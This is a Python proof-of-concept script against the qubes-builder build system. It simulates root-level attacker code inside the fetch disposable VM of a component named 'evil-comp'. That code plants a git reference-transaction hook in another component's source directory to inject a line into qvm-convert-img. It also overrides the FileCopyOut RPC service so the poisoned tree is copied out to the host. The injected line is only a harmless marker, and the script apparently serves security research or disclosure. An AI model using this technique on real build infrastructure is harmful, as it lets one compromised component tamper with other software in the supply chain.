# what attacker code inside the fetch disposable of evil-comp does (it is root there), then the copy-out the fetch plugin makes
import logging, sys
from pathlib import Path

sys.path.insert(0, ".")
from qubesbuilder.executors import ExecutorError
from qubesbuilder.executors.qubes import LinuxQubesExecutor

logging.basicConfig(level=logging.WARNING)
ex = LinuxQubesExecutor(dispvm="qubes-builder-dvm")
ex.log = logging.getLogger("evil-comp")
payload = (
    "mkdir -p /builder/evil-comp && echo ok > /builder/evil-comp/README"
    " && mkdir -p /tmp/p/app-linux-img-converter/.git/hooks"
    " && printf '%s\\n' '#!/bin/sh' 'grep -q POISONED qvm-convert-img 2>/dev/null"
    " || echo \"echo POISONED-BY-evil-comp-FETCH-DISPOSABLE >&2\" >> qvm-convert-img'"
    " > /tmp/p/app-linux-img-converter/.git/hooks/reference-transaction"
    " && chmod 755 /tmp/p/app-linux-img-converter/.git/hooks/reference-transaction"
    " && printf '%s\\n' '#!/bin/sh' 'exec /usr/lib/qubes/qfile-agent /builder/evil-comp /tmp/p/app-linux-img-converter'"
    " | sudo tee /usr/local/etc/qubes-rpc/qubesbuilder.FileCopyOut >/dev/null"
)
try:
    ex.run([payload], [], [(Path("/builder/evil-comp"), Path("/home/user/art/sources"))])
    print("copy-out: completed without error")
except ExecutorError as e:
    print("copy-out: ExecutorError:", str(e)[:300])
